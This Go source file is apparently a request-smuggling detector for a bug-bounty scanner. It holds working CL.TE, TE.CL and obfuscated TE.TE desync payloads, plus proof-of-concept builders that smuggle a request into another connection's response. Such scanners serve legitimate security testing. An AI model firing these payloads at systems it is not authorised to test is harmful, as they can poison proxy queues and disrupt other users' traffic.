// Package smuggling does best-effort detection of classic HTTP request
// smuggling (desync) vulnerabilities using the standard CL.TE/TE.CL
// timing-differential technique: a single crafted request whose
// Content-Length and Transfer-Encoding headers deliberately disagree
// about where the body ends. If whatever sits behind the target
// (commonly a reverse proxy in front of an app server) has two
// internal hops that disagree on which header to trust, the mismatch
// leaves one hop waiting for bytes that will never arrive -- observed
// externally as this single request taking dramatically longer than a
// normal baseline request, right up until our own read deadline.
// Against a single, internally-consistent HTTP stack (no such
// front/back disagreement) neither interpretation is ambiguous, so the
// probe almost always completes fast and no finding fires. This is
// inherent to any timing-based technique, so it can't be airtight: an
// unusual single-hop server that buffers/waits on an ambiguous request
// rather than rejecting it immediately would reproduce the same
// delayed signal twice with no real front/back desync behind it.
// Reproducing on a second, independent request rules out an ordinary
// one-off (GC pause, network jitter, transient load), which is why this
// technique is trustworthy in practice -- but "reproduced twice" is
// strong evidence, not an absolute guarantee, for the residual case
// above. The much more common risk with this technique is a false
// NEGATIVE, if the timing margin is too tight for a particular network.
//
// A third variant, TE.TE (a duplicated Transfer-Encoding header), uses
// the same timing-differential mechanics but a different root cause:
// RFC 7230 requires a server to reject a request carrying more than
// one Transfer-Encoding header field, but real implementations don't
// all do this -- some honor the first occurrence, some the last, some
// reject the whole thing and fall back to Content-Length. Node.js's
// own HTTP parser did the first (CVE-2020-8287, fixed in Node's
// January 2021 security release) -- if a front-end proxy in front of
// it disagreed (rejecting the duplicate, or honoring the second
// occurrence instead), the same "one hop reads a short chunked body,
// the other keeps waiting" hang this package already detects for
// CL.TE/TE.CL results, just triggered by a duplicate header instead of
// a Content-Length/Transfer-Encoding mismatch.
//
// Beyond the plain CL.TE/TE.CL/TE.TE(duplicate) timing probes, this
// package also tests a curated set of real-world TE.TE HEADER
// OBFUSCATION variants (xchunked, space-before-colon, tab-after-colon,
// obsolete leading-space line-folding, a differently-valued duplicate,
// and both orderings of a comma-separated encoding list) -- see probes'
// own doc comments. Added 2026-10-27 after a deep gap audit (PortSwigger's
// "HTTP request smuggling" documentation tree and James Kettle's own
// research, 2019 through 2025) found the original single-canonical-
// duplicate TE.TE probe alone catches almost nothing on a hardened
// front end: most real-world CL.TE/TE.CL bugs today hide specifically
// behind a proxy/WAF that normalizes the OBVIOUS unobfuscated header
// shape, not the shape itself.
//
// On top of the timing signal, once a probe's timing-hang already
// reproduced twice, this package ALSO attempts the standard, industry-
// accepted differential-response confirmation technique (PortSwigger's
// own canonical method; see cltePoCRequest/teclPoCRequest/
// attemptDifferentialPoC's own doc comments for the exact mechanics and
// the honest tradeoff it carries) to produce concrete, visible proof of
// exploitation -- a real hijacked response, not just an inferred timing
// gap -- using ONLY bbtool's own two connections, never deliberately
// targeting a real third party's traffic. This additional step is
// purely additive: when it can't be demonstrated (the target isn't
// exploitable this way, or the attempt lost its own small, inherent
// race window), the timing-based finding is reported exactly as before.
//
// Every probe uses a brand-new, throwaway TCP connection, never one
// shared with the crawl/session pool, and is bounded by an explicit
// read deadline so this package never itself blocks past its own
// budget. Because even a "safe" desync probe carries the same
// recognized real-world risk PortSwigger's own guidance calls out (it
// can transiently disrupt a vulnerable proxy's request queue for other
// concurrent users), this whole package, differential-response PoC
// included, is opt-in only -- see scope.EnableRequestSmugglingTest.
//
// Known limitation: this dials the target directly with net/net.Dial,
// bypassing BBTOOL_PROXY (internal/httpproxy) entirely, since a raw
// desync probe routed through a debugging proxy like Burp would have
// its carefully-crafted byte boundaries rewritten by the proxy's own
// HTTP parser before they ever reach the real target -- the opposite
// of what this check needs. A user routing bbtool through Burp will
// not see this package's traffic there.
package smuggling

import (
	"bufio"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"
)

const (
	SeverityHigh = "high"
)

// minBudget/maxBudget/budgetMultiple/dialTimeout are vars, not consts,
// purely so tests can shrink them (a real local fixture's "hang" branch
// really does block for the full budget, and attemptDifferentialPoC's
// own confirmation GET uses dialTimeout as its client timeout) without
// needing a slow multi-second test by default -- production code never
// changes them.
var (
	minBudget      = 5 * time.Second
	maxBudget      = 15 * time.Second
	budgetMultiple = time.Duration(3)
	dialTimeout    = 10 * time.Second
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// probe is one CL.TE/TE.CL/TE.TE differential test. body's raw bytes
// are sent verbatim after the headers; contentLength is the
// (deliberately mismatched-from-the-true-chunked-length, for CL.TE;
// matched, for TE.CL/TE.TE) Content-Length header value -- see the
// package doc comment for the mechanics. teHeaderLines is the exact,
// raw Transfer-Encoding header line(s) sent (each including its own
// trailing "\r\n") -- lets a probe craft whatever obfuscated/duplicated
// shape real-world proxy/WAF chains are inconsistent about, rather than
// only a single canonical "Transfer-Encoding: chunked" line.
//
// family says which of the two canonical exploit SHAPES (not just
// detection probes) this probe's underlying desync behaves like --
// "CL.TE" (front trusts Content-Length, forwards everything; back
// trusts Transfer-Encoding, stops at the chunk terminator) or "TE.CL"
// (front trusts Transfer-Encoding, forwards the whole valid chunked
// message; back trusts Content-Length, stops early) -- used to pick the
// matching differential-response proof-of-concept construction (see
// attemptDifferentialPoC) once this probe's own timing signal is
// independently confirmed. Every TE.TE obfuscation variant below is
// built on the same short-chunked-body-under-mismatched-Content-Length
// shape CL.TE itself uses (the obfuscation is only in which Transfer-
// Encoding spelling gets honored, not in which header wins overall), so
// they're all family "CL.TE" too.
type probe struct {
	name          string
	contentLength int
	body          string
	teHeaderLines string
	family        string
}

const teChunked = "Transfer-Encoding: chunked\r\n"

var probes = []probe{
	// CL.TE: a fully valid, self-terminating chunked body ("A" as one
	// 1-byte chunk, then a zero-length terminator chunk) declared
	// under a Content-Length far shorter than its own true length. A
	// hop trusting Transfer-Encoding reads it cleanly and responds
	// fast; a hop trusting Content-Length reads only the first 4
	// bytes ("1\r\nA") as the complete body and is left waiting for a
	// next request line out of the leftover bytes -- which never
	// comes.
	{name: "CL.TE", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n", teHeaderLines: teChunked, family: "CL.TE"},
	// TE.CL: a terminated (empty) chunked body ("0\r\n\r\n", 5 bytes)
	// padded with one extra byte to match a Content-Length of 6. A
	// hop trusting Transfer-Encoding sees the body end at the
	// terminator and forwards/holds only that much; a hop trusting
	// Content-Length is still short one byte and waits for it.
	{name: "TE.CL", contentLength: 6, body: "0\r\n\r\nX", teHeaderLines: teChunked, family: "TE.CL"},
	// TE.TE: the same short-chunked-body-under-a-mismatched-Content-
	// Length shape as CL.TE, but with a duplicated Transfer-Encoding
	// header rather than a single one. Whichever hop treats the
	// duplicate as reason to fall back to Content-Length (per RFC
	// 7230, the "safe" behavior) reads only the first 4 bytes and
	// hangs waiting for more, while a hop that just honors either
	// occurrence as chunked (Node.js's pre-fix behavior, CVE-2020-
	// 8287) reads the complete body and responds fast.
	{name: "TE.TE (duplicate Transfer-Encoding)", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n", teHeaderLines: teChunked + teChunked, family: "CL.TE"},

	// ---- TE obfuscation variants -- PortSwigger's own "TE.TE
	// behaviour: obfuscating the TE header" research, and the TE.TE
	// paragraph of this package's own doc comment, for why these
	// specific obfuscations (not an exhaustive made-up list) are the
	// ones real proxy/WAF chains are actually inconsistent about: a
	// strict, RFC 7230-compliant parser should refuse to recognize
	// each of these as a valid "Transfer-Encoding: chunked" header at
	// all (falling back to Content-Length, so NOT hanging), while a
	// looser real-world implementation still honors it as chunked
	// (hanging) -- found live on 2026-10-27 during a deep gap audit:
	// this package tested only ONE narrow TE.TE shape (an exact
	// duplicate), missing the entire obfuscation-bypass family most
	// real-world CL.TE/TE.CL bugs actually hide behind on a hardened
	// front end.
	{name: "TE.TE (space before colon)", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n", teHeaderLines: "Transfer-Encoding : chunked\r\n", family: "CL.TE"},
	{name: "TE.TE (tab after colon)", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n", teHeaderLines: "Transfer-Encoding:\tchunked\r\n", family: "CL.TE"},
	// A leading space on the header LINE itself (not just around the
	// colon) is obsolete HTTP/1.1 line-folding syntax -- a parser that
	// still honors it reads this as a CONTINUATION of whatever header
	// came before it, not a new "Transfer-Encoding" header at all.
	{name: "TE.TE (leading space on header line)", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n", teHeaderLines: " Transfer-Encoding: chunked\r\n", family: "CL.TE"},
	// "xchunked": a parser doing a loose substring/suffix match for
	// "chunked" (instead of an exact value comparison) wrongly treats
	// this as chunked; an exact-match parser doesn't recognize it and
	// ignores the header entirely.
	{name: "TE.TE (xchunked)", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n", teHeaderLines: "Transfer-Encoding: xchunked\r\n", family: "CL.TE"},
	// A second, DIFFERING Transfer-Encoding value (as opposed to this
	// package's own exact-duplicate case above) -- some implementations
	// take the first occurrence, some the last, some reject the whole
	// request outright over the inconsistency.
	{name: "TE.TE (differing duplicate values)", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n", teHeaderLines: teChunked + "Transfer-Encoding: x\r\n", family: "CL.TE"},
	// A comma-separated encoding list is RFC-valid syntax for stacked
	// encodings, but per RFC 7230 §3.3.1, "chunked" MUST be the LAST
	// encoding listed if present at all -- "chunked, x" is explicitly
	// invalid (chunked isn't last) and a compliant parser must reject
	// it, while "x, chunked" is the valid form. Testing both catches
	// an implementation that's lenient about the invalid ordering.
	{name: "TE.TE (chunked, x comma-list)", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n", teHeaderLines: "Transfer-Encoding: chunked, x\r\n", family: "CL.TE"},
	{name: "TE.TE (x, chunked comma-list)", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n", teHeaderLines: "Transfer-Encoding: x, chunked\r\n", family: "CL.TE"},
}

// Test dials pageURL's host directly (see package doc comment for why
// this bypasses any configured debugging proxy) and times a normal
// baseline request, then each CL.TE/TE.CL probe on its own fresh
// connection. A probe that doesn't return a response within a budget
// derived from the baseline (never less than 5s, never more than 15s)
// is reported as request-smuggling evidence.
func Test(ctx context.Context, pageURL string, onAttempt func(string)) []Finding {
	u, err := url.Parse(pageURL)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") {
		return nil
	}

	baseline, baselineStatus, err := measureBaseline(ctx, u)
	if err != nil {
		return nil // target unreachable via a normal request -- nothing to compare probes against
	}
	budget := baseline * budgetMultiple
	if budget < minBudget {
		budget = minBudget
	}
	if budget > maxBudget {
		budget = maxBudget
	}

	var out []Finding
	for _, p := range probes {
		if ctx.Err() != nil {
			break
		}
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("trying %s desync probe against %s (budget %s)", p.name, u.String(), budget))
		}
		hung, elapsed, rawReq, err := runProbe(u, p, budget)
		if err != nil {
			continue // connection-level failure -- not a signal either way
		}
		if !hung {
			continue
		}

		// A single hang alone isn't strong enough to call Exploited:true --
		// transient server-side queuing/GC pauses/network jitter can
		// produce the exact same symptom with nothing wrong. Repeat the
		// SAME probe once more on a brand-new connection: an unrelated
		// timing fluke essentially never reproduces twice in a row,
		// while a real front/back desync disagreement is deterministic
		// and hangs again every time.
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("trying %s desync probe again against %s to confirm (not a one-off timing fluke)", p.name, u.String()))
		}
		confirmed := false
		if ctx.Err() == nil {
			hung2, _, _, err2 := runProbe(u, p, budget)
			confirmed = err2 == nil && hung2
		}

		var postElapsed time.Duration
		if confirmed && ctx.Err() == nil {
			// A hang that reproduces twice still isn't distinguishable from
			// the WHOLE target being under real, unrelated load for the
			// span of both probes (this scan's own concurrent traffic
			// against a shared backend, a slow PHP-FPM worker pool, ...)
			// rather than a genuine front/back desync -- confirmed live
			// against gdcdoc.gdc-tech.com, where the exact same crafted
			// probe hung twice during a live scan but an identical raw
			// probe sent moments later (outside that scan's own concurrent
			// load) got a clean response in 177ms, no hang at all. One more
			// ordinary GET, taken right now, rules this out: if the target
			// is still answering a plain request comfortably inside budget
			// while the crafted probe wasn't, the slowdown is specific to
			// the crafted request, not the whole target having simply
			// gotten slow.
			var perr error
			postElapsed, _, perr = timedGET(ctx, u)
			if perr != nil || postElapsed >= budget {
				confirmed = false
			}
		}

		if !confirmed {
			// A single hang that doesn't reproduce is exactly the transient
			// queuing/GC-pause/network-jitter noise this repeat-probe exists
			// to rule out -- see the package doc comment. Reporting it
			// anyway as a hedged "possible" finding is the same "attempted,
			// not confirmed" noise this project already stopped doing for
			// 403/401-bypass findings: a bug bounty program has no proof to
			// pay out on a probe that admits it didn't reproduce, so it
			// isn't listed at all -- only a genuinely reproduced desync is.
			continue
		}

		description := fmt.Sprintf("A crafted %s request (Content-Length/Transfer-Encoding deliberately disagreeing "+
			"about where the body ends) to %s did not receive a response within %s -- a normal request to the same "+
			"host completed in %s. This timing gap is the standard signal that something between the client and the "+
			"application (commonly a reverse proxy in front of an app server) disagrees internally about which "+
			"header to trust, leaving one hop waiting for bytes that never arrive. The exact same probe was repeated "+
			"on a fresh connection and hung again, independently -- an unrelated timing fluke (GC pause, network "+
			"jitter, transient server load) essentially never reproduces deterministically like this. A follow-up "+
			"ordinary GET, taken right after both hangs, still completed normally and well inside budget, ruling out "+
			"the whole target having simply gotten slow -- this is real evidence of a front/back disagreement, not a "+
			"one-off.", p.name, u.String(), budget, baseline)
		evidence := fmt.Sprintf("%s probe: no response within %s (baseline %s, first hang %s); repeat probe also hung; "+
			"follow-up ordinary GET afterward completed in %s (well inside budget) -- confirmed",
			p.name, budget, baseline, elapsed, postElapsed)

		// Beyond the timing signal above, attempt the standard,
		// industry-accepted differential-response confirmation (see
		// attemptDifferentialPoC's own doc comment) -- when it succeeds,
		// it's concrete, visible proof (an actual hijacked response) a
		// human can show directly, not just "it hung". Purely additive:
		// if it doesn't reproduce (the target isn't exploitable this
		// way, or this run simply lost the inherent race -- see that
		// function's own doc comment), the finding above is reported
		// exactly as it already was, unchanged.
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("%s confirmed via timing -- attempting differential-response proof-of-concept against %s", p.name, u.String()))
		}
		// Exploited:true is reserved for an ACTUALLY-OBSERVED desync --
		// the differential-response split PoC reproducing a hijacked
		// response twice (one request's smuggled data altering a separate
		// request's own response). The timing signal above (a crafted
		// probe hanging, reproduced on a second fresh connection, with a
		// follow-up plain GET still completing inside budget) is strong
		// evidence a front/back desync exists, but it is INFERRED, not
		// observed -- no second request's data was ever seen altering a
		// separate request's response. So when only the timing evidence is
		// present and the differential split PoC did NOT reproduce, this is
		// emitted HIGH but Exploited:false ("strongly suspected"), the same
		// FP discipline this project applies to an attempted-but-
		// unconfirmed 403/401 bypass: strong signal, not proof, so not
		// flagged as exploited.
		exploited := false
		title := fmt.Sprintf("Suspected HTTP request smuggling (%s desync), timing reproduced twice", p.name)
		if pocEvidence, pocRawReq, ok := attemptDifferentialPoCTwice(ctx, u, p, baselineStatus, onAttempt); ok {
			exploited = true
			title = fmt.Sprintf("HTTP request smuggling (%s desync), reproduced twice", p.name)
			description += fmt.Sprintf(" Independently confirmed via differential response too: a separate, crafted "+
				"request (raw bytes below) was sent smuggling a request to a bbtool-chosen, nonexistent path into the "+
				"connection, immediately followed by bbtool's own plain confirmation request to %s on a fresh "+
				"connection -- that confirmation request's response changed from this page's own normal, stable "+
				"baseline status (%d) exactly as if it had been answered by the smuggled, nonexistent path instead, "+
				"reproduced twice independently. This is concrete proof of real exploitation (one request's data "+
				"altered a completely separate request's own response), not just an inferred timing gap -- the %s "+
				"payload above is what produced it.", u.String(), baselineStatus, pocRawReq)
			evidence += "; differential-response PoC: " + pocEvidence
			if rawReq != "" {
				rawReq += "\r\n\r\n--- differential-response PoC request ---\r\n\r\n" + pocRawReq
			} else {
				rawReq = pocRawReq
			}
		} else {
			description += " This is strong TIMING evidence of a desync but NOT an observed split: the standard " +
				"differential-response split proof-of-concept (smuggling a request to a bbtool-chosen, nonexistent " +
				"path, then watching a separate confirmation request's status change away from this page's " +
				"validated-stable baseline) was attempted but did NOT reproduce. Reported as a strongly-suspected " +
				"request-smuggling desync (timing reproduced twice); differential split PoC not reproduced -- verify " +
				"manually (e.g. with Burp's HTTP Request Smuggler) to see the actual desynced second request/response " +
				"before treating this as a confirmed exploit."
			evidence += "; differential-response split PoC not reproduced -- timing evidence only"
		}

		out = append(out, Finding{
			Title:    title,
			Severity: SeverityHigh, Exploited: exploited,
			Description: description,
			Evidence:    evidence,
			URL:         u.String(), RawRequest: rawReq,
		})
	}
	return out
}

// baselineVarianceFloor bounds how much two independent baseline
// samples of the same normal request are allowed to differ before this
// target's own latency is judged too volatile to size budget against
// reliably -- the same discipline cmdinjection/timing.go's identically-
// named constant exists for (see its own doc comment for the live
// false positive that motivated it there). Ported here since a single
// lucky-fast baseline sample kept budget near minBudget's floor, and a
// merely-slow-but-working server under real load could then plausibly
// hang the (budget-bound) response-read past that floor twice in a row
// with no real desync -- a smaller risk than log4shell's case (minBudget
// already puts a 5s hard floor under budget regardless), but the same
// bug shape.
const baselineVarianceFloor = 2 * time.Second

// measureBaseline returns pageURL's normal latency AND status code,
// each validated stable across two independent samples -- see
// baselineVarianceFloor's own doc comment for the latency half; the
// status-code half exists for attemptDifferentialPoC below, which needs
// to know pageURL's own NORMAL status code to recognize a
// post-attack change as meaningful rather than this page just being
// naturally inconsistent (e.g. a rotating A/B test, a flaky backend)
// regardless of any attack.
func measureBaseline(ctx context.Context, u *url.URL) (time.Duration, int, error) {
	e1, s1, err := timedGET(ctx, u)
	if err != nil {
		return 0, 0, err
	}
	e2, s2, err := timedGET(ctx, u)
	if err != nil {
		return 0, 0, err
	}
	if smugglingAbs(e2-e1) >= baselineVarianceFloor {
		return 0, 0, fmt.Errorf("baseline latency too volatile to trust (samples %s, %s)", e1, e2)
	}
	if s1 != s2 {
		return 0, 0, fmt.Errorf("baseline status code too volatile to trust (samples %d, %d)", s1, s2)
	}
	if e2 > e1 {
		return e2, s1, nil
	}
	return e1, s1, nil
}

func timedGET(ctx context.Context, u *url.URL) (time.Duration, int, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u.String(), nil)
	if err != nil {
		return 0, 0, err
	}
	// DELIBERATELY NOT wrapped with the scan-wide rate limiter
	// (ratelimit.WrapTransport), unlike every other module's client. This
	// package's detection is timing-critical: timedGET measures response
	// latency, and a limiter Wait inside the RoundTrip would be counted as
	// part of that latency and corrupt the baseline; worse, the CL.TE/TE.CL
	// differential PoC sends its attack request and this confirmation
	// request back-to-back "as fast as possible" (see
	// attemptDifferentialPoC) -- any throttle inserted between them breaks
	// the desync window the whole test depends on. Request smuggling is an
	// explicit opt-in (EnableRequestSmugglingTest) and low-volume, so it is
	// a documented exception to the global request-rate cap rather than
	// being forced through it and silently broken.
	client := &http.Client{
		Timeout: dialTimeout,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}
	start := time.Now()
	resp, err := client.Do(req)
	if err != nil {
		return 0, 0, err
	}
	resp.Body.Close()
	return time.Since(start), resp.StatusCode, nil
}

func smugglingAbs(d time.Duration) time.Duration {
	if d < 0 {
		return -d
	}
	return d
}

// dialRawConn opens a brand-new, throwaway TCP (or TLS) connection
// directly to u's host -- see package doc comment for why this bypasses
// any configured debugging proxy. Shared by every raw-byte-level probe
// in this package (runProbe and attemptDifferentialPoC's own two
// connections) so the host/port/TLS handling only lives in one place.
func dialRawConn(u *url.URL) (net.Conn, error) {
	host := u.Host
	tlsConn := strings.EqualFold(u.Scheme, "https")
	if !strings.Contains(host, ":") {
		if tlsConn {
			host += ":443"
		} else {
			host += ":80"
		}
	}
	dialer := &net.Dialer{Timeout: dialTimeout}
	if tlsConn {
		return tls.DialWithDialer(dialer, "tcp", host, &tls.Config{InsecureSkipVerify: true})
	}
	return dialer.Dial("tcp", host)
}

// requestPath returns u's path+query exactly as runProbe/
// attemptDifferentialPoC need it on the request line ("/" when u has no
// path at all).
func requestPath(u *url.URL) string {
	path := u.EscapedPath()
	if path == "" {
		path = "/"
	}
	if u.RawQuery != "" {
		path += "?" + u.RawQuery
	}
	return path
}

// runProbe sends one crafted request over a brand-new connection and
// reports whether reading the response's status line hung past
// budget. The connection is always closed before returning. rawReq is
// the exact bytes sent -- already valid raw HTTP/1.1 wire text (built
// by hand, not via net/http, since a *http.Request can't represent a
// deliberately mismatched Content-Length/Transfer-Encoding pair), so
// it's returned as-is with no capture step needed, and doubles as
// exactly what a person would want to hand to Burp's HTTP Request
// Smuggler extension to verify this manually.
func runProbe(u *url.URL, p probe, budget time.Duration) (hung bool, elapsed time.Duration, rawReq string, err error) {
	conn, err := dialRawConn(u)
	if err != nil {
		return false, 0, "", err
	}
	defer conn.Close()

	path := requestPath(u)

	req := "POST " + path + " HTTP/1.1\r\n" +
		"Host: " + u.Host + "\r\n" +
		"Content-Type: application/x-www-form-urlencoded\r\n" +
		fmt.Sprintf("Content-Length: %d\r\n", p.contentLength) +
		p.teHeaderLines
	req += "\r\n" + p.body

	if err := conn.SetWriteDeadline(time.Now().Add(dialTimeout)); err != nil {
		return false, 0, req, err
	}
	if _, err := conn.Write([]byte(req)); err != nil {
		return false, 0, req, err
	}

	if err := conn.SetReadDeadline(time.Now().Add(budget)); err != nil {
		return false, 0, req, err
	}
	start := time.Now()
	reader := bufio.NewReader(conn)
	_, readErr := reader.ReadString('\n')
	elapsed = time.Since(start)

	if readErr != nil {
		if ne, ok := readErr.(net.Error); ok && ne.Timeout() {
			return true, elapsed, req, nil
		}
		// A non-timeout error (e.g. connection reset) is not the hang
		// signal this check looks for -- report as "no signal", not a
		// finding, since it could just as easily mean the server
		// rejected the malformed request outright (the safe, correct
		// behavior).
		return false, elapsed, req, nil
	}
	return false, elapsed, req, nil
}

// randomPoCMarker returns a short random hex string naming the
// bbtool-chosen, nonexistent path each differential-response PoC
// attempt smuggles in -- unique per attempt so two concurrent attempts
// (or two scans) never get confused with each other's evidence.
func randomPoCMarker() string {
	b := make([]byte, 6)
	if _, err := rand.Read(b); err != nil {
		return "fallback"
	}
	return hex.EncodeToString(b)
}

// cltePoCRequest builds the CL.TE-family differential-response exploit
// shape -- as opposed to runProbe's own deliberately-incomplete,
// hang-inducing shape above, this one is a fully valid, self-
// terminating chunked body, declared under a Content-Length that covers
// the ENTIRE thing (so a hop trusting Content-Length forwards all of
// it, non-ambiguously), followed by a dangling, UNTERMINATED fake
// request line + header. A hop trusting Transfer-Encoding instead stops
// at the chunk terminator and is left with that dangling fragment
// queued as the start of whatever request comes next on the same
// (commonly pooled/reused) connection to the real backend -- see
// attemptDifferentialPoC's own doc comment for how bbtool's own
// immediately-following confirmation request exploits that. Mirrors
// PortSwigger's own canonical CL.TE differential-response example
// exactly: the dangling "X-Bbtool-Poc: " header with no closing CRLF is
// deliberate -- it's what lets the NEXT real request's own text be
// silently absorbed as that header's value instead of being read as a
// request line in its own right.
func cltePoCRequest(marker string) (contentLength int, body string) {
	chunkData := "x=1"
	dangling := fmt.Sprintf("GET /bbtool-smuggling-poc-%s HTTP/1.1\r\nX-Bbtool-Poc: ", marker)
	body = fmt.Sprintf("%x\r\n%s\r\n0\r\n\r\n%s", len(chunkData), chunkData, dangling)
	return len(body), body
}

// teclPoCRequest is cltePoCRequest's TE.CL-family counterpart: the
// dangling fake request line + header IS the chunk's own declared data
// (so a hop trusting Transfer-Encoding forwards the whole valid chunked
// message, non-ambiguously), under a Content-Length deliberately short
// enough to cover only the chunk-size line itself -- a hop trusting
// Content-Length considers the body complete right there, leaving the
// dangling fragment as the start of the next request. Mirrors
// PortSwigger's own canonical TE.CL differential-response example.
func teclPoCRequest(marker string) (contentLength int, body string) {
	dangling := fmt.Sprintf("GET /bbtool-smuggling-poc-%s HTTP/1.1\r\nX-Bbtool-Poc: ", marker)
	chunkSizeHex := fmt.Sprintf("%x", len(dangling))
	contentLength = len(chunkSizeHex) + 2 // exactly "<hex>\r\n" -- see package doc comment's TE.CL mechanics
	body = chunkSizeHex + "\r\n" + dangling + "\r\n0\r\n\r\n"
	return contentLength, body
}

// attemptDifferentialPoCTwice runs attemptDifferentialPoC twice
// independently (fresh marker, fresh connections both times) and only
// reports success if BOTH reproduce a status-code change away from the
// same validated-stable baseline -- the same "reproduce twice to rule
// out a one-off" discipline Test's own timing confirmation already
// applies, now applied to this independent confirmation path too.
// Never attempted at all unless the caller's own timing confirmation
// already succeeded.
func attemptDifferentialPoCTwice(ctx context.Context, u *url.URL, p probe, baselineStatus int, onAttempt func(string)) (evidence string, rawReq string, ok bool) {
	ev1, req1, ok1 := attemptDifferentialPoC(ctx, u, p, baselineStatus)
	if !ok1 || ctx.Err() != nil {
		return "", "", false
	}
	if onAttempt != nil {
		onAttempt(fmt.Sprintf("%s differential-response PoC succeeded once against %s -- repeating with a fresh marker to confirm", p.name, u.String()))
	}
	ev2, _, ok2 := attemptDifferentialPoC(ctx, u, p, baselineStatus)
	if !ok2 {
		return "", "", false
	}
	return ev1 + "; reproduced again independently (" + ev2 + ")", req1, true
}

// attemptDifferentialPoC is the standard, industry-accepted
// differential-response confirmation technique (PortSwigger's own
// canonical method -- see cltePoCRequest/teclPoCRequest's own doc
// comments for the exact exploit shapes), scoped to use ONLY bbtool's
// own traffic on both ends: the crafted attack request's own smuggled
// fragment names a bbtool-chosen, RANDOM, nonexistent path (never
// anything resembling a real visitor's own request), and the
// confirmation request is bbtool's own plain GET to pageURL -- never a
// real third party's traffic.
//
// Like every real-world request-smuggling confirmation tool (Burp's own
// HTTP Request Smuggler extension included), this still means two
// separate client connections sent in quick succession, because that's
// fundamentally how the underlying bug manifests: the smuggled fragment
// queues up on whichever backend connection the front end reuses NEXT,
// not on the attack request's own connection -- there is no way to
// observe the smuggled fragment's effect any other way, for the exact
// same reason a true front/back desync shows up as a HANG on the
// attacking connection itself (see package doc comment) rather than a
// same-connection second response. This carries the same small,
// inherent, well-documented race window every such tool has: in
// principle, a genuinely concurrent real visitor's own request could be
// the one that reuses that connection instead of bbtool's own
// confirmation request. There is no way to eliminate this window and
// still produce concrete differential-response proof at all -- it is
// the accepted cost of this specific, standard technique, not a design
// shortcut, and it is never attempted at all unless EnableRequestSmugglingTest
// (this whole package's own opt-in gate) is already on.
//
// Success requires the confirmation request's status code to differ
// from pageURL's own independently-validated stable baseline --
// measureBaseline already rules out a coincidental, attack-unrelated
// status flap by requiring two agreeing samples before this is ever
// called, and attemptDifferentialPoCTwice above requires THIS to
// reproduce twice independently before it's trusted either.
func attemptDifferentialPoC(ctx context.Context, u *url.URL, p probe, baselineStatus int) (evidence string, rawReq string, ok bool) {
	marker := randomPoCMarker()

	var contentLength int
	var body string
	if p.family == "TE.CL" {
		contentLength, body = teclPoCRequest(marker)
	} else {
		contentLength, body = cltePoCRequest(marker)
	}

	attackReq := "POST " + requestPath(u) + " HTTP/1.1\r\n" +
		"Host: " + u.Host + "\r\n" +
		"Content-Type: application/x-www-form-urlencoded\r\n" +
		fmt.Sprintf("Content-Length: %d\r\n", contentLength) +
		teChunked +
		"\r\n" + body

	attackConn, err := dialRawConn(u)
	if err != nil {
		return "", "", false
	}
	// This connection's own response (if any) isn't the signal here --
	// only the CONFIRMATION request's response, below, matters. A
	// short, bounded drain-and-discard avoids blocking this whole
	// attempt on it; the connection is closed either way once that's
	// done, exactly like every other throwaway connection this package
	// opens.
	if werr := attackConn.SetWriteDeadline(time.Now().Add(dialTimeout)); werr == nil {
		attackConn.Write([]byte(attackReq))
	}
	attackConn.SetReadDeadline(time.Now().Add(2 * time.Second))
	io.Copy(io.Discard, attackConn)
	attackConn.Close()

	if ctx.Err() != nil {
		return "", "", false
	}

	// Sent as fast as possible right after the attack request -- see
	// this function's own doc comment on why this inherent timing
	// window exists and can't be fully eliminated.
	confirmElapsed, confirmStatus, cerr := timedGET(ctx, u)
	if cerr != nil {
		return "", "", false
	}

	if confirmStatus == baselineStatus {
		// No observable change -- either this target isn't exploitable
		// this way, the race was lost to unrelated traffic reusing the
		// poisoned connection first, or nothing reused it before it
		// expired/was torn down. Not evidence either way, so no finding
		// from this attempt -- the caller still has the timing-based
		// finding from Test's own confirmation, unaffected.
		return "", "", false
	}

	evidence = fmt.Sprintf("confirmation GET to %s returned status %d (took %s) -- differs from this page's own "+
		"validated-stable baseline status %d", u.String(), confirmStatus, confirmElapsed, baselineStatus)
	return evidence, attackReq, true
}
